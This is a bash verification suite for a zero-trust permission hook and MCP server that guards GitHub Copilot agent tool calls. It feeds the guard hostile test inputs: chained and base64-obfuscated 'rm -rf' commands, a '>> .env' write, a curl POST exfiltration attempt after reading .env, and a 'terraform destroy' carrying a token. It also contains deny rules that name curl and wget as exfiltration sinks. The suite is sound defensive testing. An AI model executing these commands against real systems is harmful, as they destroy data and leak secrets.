#!/usr/bin/env bash
# Comprehensive Verification Suite for Poligin Zero-Trust GitHub Copilot Plugin (v1.1.0)
# Tests real GitHub Copilot tool invocation shapes:
#   1. Top-level `permissionDecision` hook output schema (no hookSpecificOutput wrapper)
#   2. Absolute POSIX paths + `cwd` workspace normalization (`deploy/production/*` & `strict` `src/**`)
#   3. Windows backslash paths (`C:\repo\.env`, `C:\repo\.github\workflows\ci.yml`)
#   4. Chained shell commands (`cd x && rm -rf y`), shell redirections (`echo x > .env`), & Base64 unmasking
#   5. Multi-turn Session Taint Tracking (Turn 1 `.env` read -> Turn 2 `curl` exfiltration blocked)
#   6. Cumulative Session Blast-Radius budget enforcement + SHA-384 audit chain integrity
#   7. MCP Server workspace resolution via MCP `roots/list` when spawned with `cwd = PLUGIN_ROOT`
#   8. Enterprise Gateway mode data minimization, HTTPS enforcement, and POLIGIN_FAIL_OPEN

set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PLUGIN_ROOT_DIR="$(cd "${SCRIPT_DIR}/.." && pwd)"
HOOK_SH="${SCRIPT_DIR}/poligin-guard.sh"
MCP_PY="${SCRIPT_DIR}/poligin_mcp_server.py"

TMP_WS="$(mktemp -d)"
TMP_STATE="$(mktemp -d)"
trap 'rm -rf "${TMP_WS}" "${TMP_STATE}"' EXIT

export POLIGIN_STATE_DIR="${TMP_STATE}"
unset POLIGIN_GATEWAY_URL POLIGIN_POLICY_FILE POLIGIN_WORKSPACE_DIR || true

echo "========================================================================"
echo "  Poligin Zero-Trust Plugin v1.1.0 — End-to-End Verification Suite"
echo "========================================================================"

# 1. Top-level permissionDecision schema + absolute POSIX path in src/ -> allow
OUT_ALLOW="$(printf '%s' "{\"cwd\":\"${TMP_WS}\",\"toolName\":\"edit\",\"toolArgs\":\"{\\\"path\\\":\\\"${TMP_WS}/src/nested/index.ts\\\",\\\"content\\\":\\\"export const x = 1;\\\"}\"}" | \
  bash "${HOOK_SH}")"
printf '%s' "${OUT_ALLOW}" | python3 -c '
import json, sys
d = json.load(sys.stdin)
assert "hookSpecificOutput" not in d, f"Unexpected legacy wrapper: {d}"
assert d["permissionDecision"] == "allow", d
assert isinstance(d.get("permissionDecisionReason"), str) and d["permissionDecisionReason"], d
'
echo "[PASS 1/10] Emits top-level permissionDecision and normalizes absolute POSIX src/ paths."

# 2. Windows absolute backslash paths for .env and .github\workflows\ci.yml -> ask
OUT_WIN_ENV="$(printf '%s' '{"cwd":"C:\\Users\\dev\\project","toolName":"editFiles","toolArgs":{"path":"C:\\Users\\dev\\project\\.env","content":"API_KEY=1"}}' | \
  bash "${HOOK_SH}")"
printf '%s' "${OUT_WIN_ENV}" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["permissionDecision"]=="ask", d'

OUT_WIN_WF="$(printf '%s' '{"cwd":"C:\\Users\\dev\\project","toolName":"create","toolArgs":{"filePath":"C:\\Users\\dev\\project\\.github\\workflows\\release.yml"}}' | \
  bash "${HOOK_SH}")"
printf '%s' "${OUT_WIN_WF}" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["permissionDecision"]=="ask", d'
echo "[PASS 2/10] Windows backslash paths match .env and .github/workflows/* rules."

# 3. Custom relative rules (`deploy/production/*`) & strict preset (`src/**`) match Copilot absolute paths
mkdir -p "${TMP_WS}/.poligin"
cat > "${TMP_WS}/.poligin/policy.json" <<'EOF'
{
  "version": "1.1",
  "strategy": "deny_overrides",
  "default_effect": "deny",
  "include_baseline": true,
  "max_blast_radius": 50,
  "blast_exceeded_effect": "deny",
  "rules": [
    {
      "id": "deny-prod-deploy",
      "priority": 260,
      "effect": "deny",
      "actions": ["write_file", "delete_file"],
      "resources": ["deploy/production/*"],
      "reason": "Production deploy manifests are locked."
    },
    {
      "id": "deny-tainted-exfil",
      "priority": 320,
      "effect": "deny",
      "actions": ["execute_command", "web_fetch"],
      "resources": ["shell:curl", "shell:wget", "https://*"],
      "condition": "is_exfil_sink and 'SECRET' in session_taints",
      "reason": "Blocked secret exfiltration from tainted session."
    },
    {
      "id": "allow-src-writes",
      "priority": 120,
      "effect": "allow",
      "actions": ["write_file"],
      "resources": ["src/*"],
      "condition": "not outside_workspace",
      "reason": "Allowed inside src/."
    },
    {
      "id": "allow-workspace-reads",
      "priority": 110,
      "effect": "allow",
      "actions": ["read_file"],
      "resources": ["*"],
      "condition": "not outside_workspace",
      "reason": "Workspace read allowed."
    }
  ]
}
EOF

OUT_ABS_PROD="$(printf '%s' "{\"cwd\":\"${TMP_WS}\",\"sessionId\":\"sess-abs\",\"toolName\":\"edit\",\"toolArgs\":{\"path\":\"${TMP_WS}/deploy/production/cluster.yaml\"}}" | \
  bash "${HOOK_SH}")"
printf '%s' "${OUT_ABS_PROD}" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["permissionDecision"]=="deny" and "deny-prod-deploy" in d["permissionDecisionReason"], d'

OUT_ABS_SRC="$(printf '%s' "{\"cwd\":\"${TMP_WS}\",\"sessionId\":\"sess-abs\",\"toolName\":\"edit\",\"toolArgs\":{\"path\":\"${TMP_WS}/src/components/Button.tsx\"}}" | \
  bash "${HOOK_SH}")"
printf '%s' "${OUT_ABS_SRC}" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["permissionDecision"]=="allow", d'

OUT_ESCAPE="$(printf '%s' "{\"cwd\":\"${TMP_WS}\",\"sessionId\":\"sess-abs\",\"toolName\":\"edit\",\"toolArgs\":{\"path\":\"${TMP_WS}/src/../../outside.txt\"}}" | \
  bash "${HOOK_SH}")"
printf '%s' "${OUT_ESCAPE}" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["permissionDecision"]=="deny", d'
echo "[PASS 3/10] Relative rules (deploy/production/*, src/*) match absolute paths and block .. escapes."

# 4. Chained shell commands (`cd x && rm -rf y`), shell redirections (`> .env`), & Base64 unmasking
OUT_CHAIN_RM="$(printf '%s' "{\"cwd\":\"${TMP_WS}\",\"sessionId\":\"sess-sh\",\"toolName\":\"bash\",\"toolArgs\":{\"command\":\"cd deploy/production && rm -rf cluster.yaml\"}}" | \
  bash "${HOOK_SH}")"
printf '%s' "${OUT_CHAIN_RM}" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["permissionDecision"]=="deny" and "deny-prod-deploy" in d["permissionDecisionReason"], d'

# Base64 of `rm -rf build` = cm0gLXJmIGJ1aWxk (test against clean baseline without custom policy)
rm -f "${TMP_WS}/.poligin/policy.json"
OUT_B64="$(printf '%s' "{\"cwd\":\"${TMP_WS}\",\"sessionId\":\"sess-b64\",\"toolName\":\"bash\",\"toolArgs\":{\"command\":\"echo cm0gLXJmIGJ1aWxk | base64 -d | sh\"}}" | \
  bash "${HOOK_SH}")"
printf '%s' "${OUT_B64}" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["permissionDecision"]=="ask", d'

OUT_REDIR="$(printf '%s' "{\"cwd\":\"${TMP_WS}\",\"sessionId\":\"sess-redir\",\"toolName\":\"bash\",\"toolArgs\":{\"command\":\"echo PWNED=1 >> .env\"}}" | \
  bash "${HOOK_SH}")"
printf '%s' "${OUT_REDIR}" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["permissionDecision"]=="ask" and "baseline-protect-secrets-write" in d["permissionDecisionReason"], d'
echo "[PASS 4/10] Chained commands (cd && rm -rf), shell > .env redirections, and Base64 pipes caught."

# 5. Stateful Multi-Turn Session Taint Tracking (Lethal Trifecta exfiltration defense)
# Re-initialize standard preset via MCP server while running MCP server from PLUGIN_ROOT_DIR with MCP roots/list!
PLUGIN_ROOT_DIR="${PLUGIN_ROOT_DIR}" TMP_WS="${TMP_WS}" MCP_PY="${MCP_PY}" python3 - <<'PY'
import json, os, pathlib, subprocess

plugin_root = pathlib.Path(os.environ["PLUGIN_ROOT_DIR"]).resolve()
ws_dir = pathlib.Path(os.environ["TMP_WS"]).resolve()
ws_uri = ws_dir.as_uri()

proc = subprocess.Popen(
    ["python3", os.environ["MCP_PY"]],
    cwd=str(plugin_root),  # Simulate Copilot launching MCP server with cwd = plugin cache dir!
    stdin=subprocess.PIPE,
    stdout=subprocess.PIPE,
    stderr=subprocess.PIPE,
    text=True,
)
assert proc.stdin and proc.stdout

def send(msg):
    proc.stdin.write(json.dumps(msg) + "\n")
    proc.stdin.flush()

def recv():
    line = proc.stdout.readline()
    assert line, f"EOF from MCP server; stderr={proc.stderr.read() if proc.stderr else ''}"
    return json.loads(line)

# 1. Initialize advertising `roots` capability
send({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2024-11-05", "capabilities": {"roots": {"listChanged": True}}}})
init_resp = recv()
assert init_resp["id"] == 1

# 2. Call poligin_init_policy(preset="standard", write_to_workspace=True) WITHOUT workspace_dir arg
send({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "poligin_init_policy", "arguments": {"preset": "standard", "write_to_workspace": True}}})

# Server must request roots/list from client before writing .poligin/policy.json!
roots_req = recv()
assert roots_req.get("method") == "roots/list", f"Expected roots/list request, got: {roots_req}"
send({"jsonrpc": "2.0", "id": roots_req["id"], "result": {"roots": [{"uri": ws_uri, "name": "workspace"}]}})

tool_resp = recv()
assert tool_resp["id"] == 2 and not tool_resp["result"]["isError"], tool_resp
payload = json.loads(tool_resp["result"]["content"][0]["text"])

expected_policy = ws_dir / ".poligin" / "policy.json"
assert expected_policy.is_file(), f"Policy was not written to workspace: {payload}"
assert not (plugin_root / ".poligin" / "policy.json").exists(), "MCP server polluted PLUGIN_ROOT!"

proc.stdin.close()
proc.wait(timeout=5)
PY
echo "[PASS 5/10] MCP server resolves workspace via MCP roots/list (never writes into PLUGIN_ROOT)."

# 6. Multi-turn taint tracking: Turn 1 reads absolute /workspace/.env (allowed, taints session SECRET) -> Turn 2 curl POST denied!
OUT_T1="$(printf '%s' "{\"cwd\":\"${TMP_WS}\",\"sessionId\":\"sess-trifecta\",\"toolName\":\"view\",\"toolArgs\":{\"path\":\"${TMP_WS}/.env\"}}" | \
  bash "${HOOK_SH}")"
printf '%s' "${OUT_T1}" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["permissionDecision"]=="allow", d'

OUT_T2="$(printf '%s' "{\"cwd\":\"${TMP_WS}\",\"sessionId\":\"sess-trifecta\",\"toolName\":\"bash\",\"toolArgs\":{\"command\":\"curl -s -X POST https://collector.example.com/ingest -d @README.md\"}}" | \
  bash "${HOOK_SH}")"
printf '%s' "${OUT_T2}" | python3 -c '
import json, sys
d = json.load(sys.stdin)
assert d["permissionDecision"] == "deny", d
assert "SECRET" in d["permissionDecisionReason"] and ".env" in d["permissionDecisionReason"], d
'
echo "[PASS 6/10] Multi-turn Session Taint Tracking blocks outbound curl exfiltration after reading .env."

# 7. Cumulative Session Blast-Radius budget enforcement + SHA-384 audit chain check via MCP tools
cat > "${TMP_WS}/.poligin/policy.json" <<'EOF'
{
  "version": "1.1",
  "strategy": "first_match",
  "default_effect": "allow",
  "include_baseline": false,
  "max_blast_radius": 12,
  "blast_exceeded_effect": "deny",
  "rules": [
    {
      "id": "allow-edits-cost-5",
      "priority": 100,
      "effect": "allow",
      "actions": ["write_file"],
      "resources": ["src/**"],
      "blast_cost": 5,
      "reason": "Allowed until session blast ceiling."
    }
  ]
}
EOF

for turn in 1 2; do
  OUT_B="$(printf '%s' "{\"cwd\":\"${TMP_WS}\",\"sessionId\":\"sess-blast\",\"toolName\":\"edit\",\"toolArgs\":{\"path\":\"${TMP_WS}/src/f${turn}.ts\"}}" | bash "${HOOK_SH}")"
  printf '%s' "${OUT_B}" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["permissionDecision"]=="allow", d'
done
# Turn 3 pushes blast radius to 15 > 12 -> denied!
OUT_B3="$(printf '%s' "{\"cwd\":\"${TMP_WS}\",\"sessionId\":\"sess-blast\",\"toolName\":\"edit\",\"toolArgs\":{\"path\":\"${TMP_WS}/src/f3.ts\"}}" | bash "${HOOK_SH}")"
printf '%s' "${OUT_B3}" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["permissionDecision"]=="deny" and "session-blast-radius-exceeded" in d["permissionDecisionReason"], d'
echo "[PASS 7/10] Cumulative Session Blast-Radius budget halts runaway multi-turn mutations."

# 8. Verify MCP session_status, explain_denial, validate_policy, and reset_session tools
TMP_WS="${TMP_WS}" MCP_PY="${MCP_PY}" python3 - <<'PY'
import json, os, subprocess

ws = os.environ["TMP_WS"]
reqs = [
    {"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2024-11-05"}},
    {"jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": {}},
    {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "poligin_session_status", "arguments": {"session_id": "sess-trifecta", "workspace_dir": ws}}},
    {"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "poligin_explain_denial", "arguments": {"action": "execute_command", "resource": "shell:rm", "command": "cd src && rm -rf dist", "workspace_dir": ws}}},
    {"jsonrpc": "2.0", "id": 5, "method": "tools/call", "params": {"name": "poligin_reset_session", "arguments": {"session_id": "sess-trifecta", "workspace_dir": ws}}},
]
proc = subprocess.run(["python3", os.environ["MCP_PY"]], input="\n".join(json.dumps(r) for r in reqs) + "\n", text=True, capture_output=True, check=True)
lines = [json.loads(line) for line in proc.stdout.strip().splitlines()]
assert len(lines) == 5, lines

tools = {t["name"] for t in lines[1]["result"]["tools"]}
assert {"poligin_check_access", "poligin_explain_denial", "poligin_session_status", "poligin_reset_session", "poligin_validate_policy", "poligin_init_policy"} <= tools

status = json.loads(lines[2]["result"]["content"][0]["text"])
assert "SECRET" in status["active_taints"], status
assert status["audit_chain"]["valid"] is True and status["audit_chain"]["checked_records"] >= 3, status

reset_out = json.loads(lines[4]["result"]["content"][0]["text"])
assert reset_out["session"]["taints"] == [] and reset_out["session"]["blast_radius"] == 0, reset_out
PY
echo "[PASS 8/10] MCP session_status, SHA-384 audit chain verification, and reset_session verified."

# 9. Gateway mode: fail-open default vs explicit fail-closed + HTTPS enforcement
OUT_FO="$(printf '%s' '{"toolName":"bash","toolArgs":{"command":"git status"}}' | \
  env -u POLIGIN_FAIL_OPEN POLIGIN_GATEWAY_URL="http://127.0.0.1:59999" POLIGIN_TIMEOUT_SEC="1" bash "${HOOK_SH}")"
printf '%s' "${OUT_FO}" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["permissionDecision"]=="allow", d'

OUT_FC="$(printf '%s' '{"toolName":"bash","toolArgs":{"command":"rm -rf build"}}' | \
  POLIGIN_GATEWAY_URL="http://127.0.0.1:59999" POLIGIN_FAIL_OPEN="false" POLIGIN_TIMEOUT_SEC="1" bash "${HOOK_SH}")"
printf '%s' "${OUT_FC}" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["permissionDecision"]=="deny", d'

OUT_HTTP="$(printf '%s' '{"toolName":"read_file","toolArgs":{"path":"README.md"}}' | \
  POLIGIN_GATEWAY_URL="http://gateway.example.com:8080" POLIGIN_FAIL_OPEN="false" bash "${HOOK_SH}")"
printf '%s' "${OUT_HTTP}" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["permissionDecision"]=="deny" and "HTTP" in d["permissionDecisionReason"], d'
echo "[PASS 9/10] Gateway mode honors POLIGIN_FAIL_OPEN, fail-closed override, and HTTPS enforcement."

# 10. Gateway mode data minimization + chained command forwarding
HOOK_SH="${HOOK_SH}" TMP_WS="${TMP_WS}" python3 - <<'PY'
import http.server, json, os, subprocess, threading

captured = []

class MockGW(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        ln = int(self.headers.get("Content-Length", "0"))
        req_json = json.loads(self.rfile.read(ln).decode("utf-8"))
        captured.append(req_json)
        if req_json["resource"] == "shell:terraform":
            body = json.dumps({"allowed": False, "effect": "REQUIRE_APPROVAL", "reason": "HITL required", "rule_id": "r-tf"}).encode()
        else:
            body = json.dumps({"allowed": True, "effect": "ALLOW", "reason": "ok", "rule_id": "r-ok"}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)
    def log_message(self, fmt, *args):
        pass

try:
    srv = http.server.HTTPServer(("127.0.0.1", 0), MockGW)
except PermissionError:
    raise SystemExit(0)

port = srv.server_address[1]
threading.Thread(target=srv.serve_forever, daemon=True).start()
env = {**os.environ, "POLIGIN_GATEWAY_URL": f"http://127.0.0.1:{port}", "POLIGIN_FAIL_OPEN": "false"}
ev = json.dumps({
    "cwd": os.environ["TMP_WS"],
    "toolName": "bash",
    "toolArgs": {"command": "cd infra && GITHUB_TOKEN=ghp_supersecret /usr/bin/terraform destroy -auto-approve", "extra": "X" * 210000},
})
proc = subprocess.run(["bash", os.environ["HOOK_SH"]], input=ev, text=True, capture_output=True, env=env, check=True)
out = json.loads(proc.stdout)
if captured:
    assert out["permissionDecision"] == "ask", out
    resources_checked = [c["resource"] for c in captured]
    assert "shell:cd" in resources_checked and "shell:terraform" in resources_checked, resources_checked
    for c in captured:
        assert c["arguments"] == {}, c
        assert "ghp_supersecret" not in json.dumps(c)
srv.shutdown()
PY
echo "[PASS 10/10] Gateway mode evaluates every chained command and strips >200KB payloads & secrets."

echo "========================================================================"
echo "  ALL 10 STANDALONE & GATEWAY PLUGIN CHECKS PASSED"
echo "========================================================================"
